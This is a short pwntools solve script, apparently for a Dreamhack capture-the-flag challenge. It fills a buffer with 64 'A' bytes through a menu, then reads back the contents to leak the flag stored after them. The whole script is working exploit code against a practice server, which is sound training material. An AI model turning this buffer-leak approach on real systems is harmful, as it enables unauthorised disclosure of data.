from pwn import *
p = remote("host8.dreamhack.games", 24125)

def menu(n):
    p.sendlineafter(b"[*] input : ", str(n).encode())

menu(2)
p.sendlineafter(b"Enter file contents : ", b"A" * 64)
menu(1)
menu(3)
p.recvuntil(b"contents : ")
leak = p.recvline().strip()
flag = leak[64:]
print(flag)

p.interactive()